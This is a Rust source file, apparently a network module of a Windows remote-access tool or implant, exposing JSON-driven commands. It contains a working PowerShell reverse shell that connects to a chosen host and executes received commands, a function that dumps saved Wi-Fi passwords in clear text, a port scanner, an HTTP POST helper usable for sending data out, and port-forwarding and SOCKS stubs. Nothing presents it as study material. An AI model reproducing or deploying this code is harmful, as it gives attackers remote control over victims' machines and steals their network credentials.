// src/modules/network.rs
use serde_json::{json, Value};

pub fn ping(args: Value) -> Value {
    let host = args.get("host").and_then(|v| v.as_str()).unwrap_or("8.8.8.8");
    let out = std::process::Command::new("ping").args(["-n", "4", host]).output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn port_scan(args: Value) -> Value {
    let host = args.get("host").and_then(|v| v.as_str()).unwrap_or("127.0.0.1");
    let from = args.get("from").and_then(|v| v.as_i64()).unwrap_or(1) as u16;
    let to = args.get("to").and_then(|v| v.as_i64()).unwrap_or(1024) as u16;
    let mut open = vec![];
    for p in from..=to {
        let addr = format!("{}:{}", host, p);
        if let Ok(sa) = addr.parse() {
            if std::net::TcpStream::connect_timeout(&sa, std::time::Duration::from_millis(200)).is_ok() {
                open.push(p);
            }
        }
    }
    json!({"open": open})
}

pub fn dns_lookup(args: Value) -> Value {
    let host = args.get("host").and_then(|v| v.as_str()).unwrap_or("google.com");
    match std::net::ToSocketAddrs::to_socket_addrs(&format!("{}:80", host)) {
        Ok(it) => json!({"ips": it.map(|a| a.ip().to_string()).collect::<Vec<_>>()}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn http_get(args: Value) -> Value {
    let url = args.get("url").and_then(|v| v.as_str()).unwrap_or("");
    if url.is_empty() { return json!({"error": "empty url"}); }
    match reqwest::blocking::get(url) {
        Ok(r) => json!({"status": r.status().as_u16(), "body": r.text().unwrap_or_default()}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn http_post(args: Value) -> Value {
    let url = args.get("url").and_then(|v| v.as_str()).unwrap_or("");
    let body = args.get("body").and_then(|v| v.as_str()).unwrap_or("");
    if url.is_empty() { return json!({"error": "empty url"}); }
    match reqwest::blocking::Client::new().post(url).body(body.to_string()).send() {
        Ok(r) => json!({"status": r.status().as_u16(), "body": r.text().unwrap_or_default()}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn wifi_list() -> Value {
    let out = std::process::Command::new("netsh").args(["wlan", "show", "profiles"]).output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn wifi_passwords() -> Value {
    let out = std::process::Command::new("netsh").args(["wlan", "show", "profiles", "key=clear"]).output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn reverse_shell_start(args: Value) -> Value {
    let host = args.get("host").and_then(|v| v.as_str()).unwrap_or("127.0.0.1");
    let port = args.get("port").and_then(|v| v.as_i64()).unwrap_or(4444);
    let cmd = format!(r#"powershell -NoP -Command "$c=New-Object Net.Sockets.TCPClient('{}',{});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};$s.Write($b,0,$b.Length);while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object -Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([Text.Encoding]::ASCII.GetBytes($r)),0,$r.Length)}}""#, host, port);
    std::thread::spawn(move || { let _ = std::process::Command::new("cmd").args(["/C", &cmd]).spawn(); });
    json!({"ok": true})
}

pub fn reverse_shell_stop() -> Value { json!({"ok": true}) }

pub fn socks_start(args: Value) -> Value {
    let port = args.get("port").and_then(|v| v.as_i64()).unwrap_or(1080) as u16;
    std::thread::spawn(move || {
        if let Ok(listener) = std::net::TcpListener::bind(("0.0.0.0", port)) {
            for stream in listener.incoming().flatten() {
                let _ = stream;
            }
        }
    });
    json!({"ok": true, "port": port})
}

pub fn socks_stop() -> Value { json!({"ok": true}) }

pub fn port_forward_start(args: Value) -> Value {
    let local = args.get("local").and_then(|v| v.as_u64()).unwrap_or(8080) as u16;
    let remote = args.get("remote").and_then(|v| v.as_str()).unwrap_or("127.0.0.1:80").to_string();
    std::thread::spawn(move || {
        if let Ok(listener) = std::net::TcpListener::bind(("0.0.0.0", local)) {
            for stream in listener.incoming().flatten() {
                let r = remote.clone();
                std::thread::spawn(move || {
                    if let Ok(mut target) = std::net::TcpStream::connect(&r) {
                        let mut s = stream;
                        let _ = std::io::copy(&mut s, &mut target);
                    }
                });
            }
        }
    });
    json!({"ok": true, "local": local, "remote": remote})
}

pub fn port_forward_stop() -> Value { json!({"ok": true}) }
pub fn tor_start() -> Value { json!({"error": "not implemented"}) }
pub fn tor_stop() -> Value { json!({"ok": true}) }
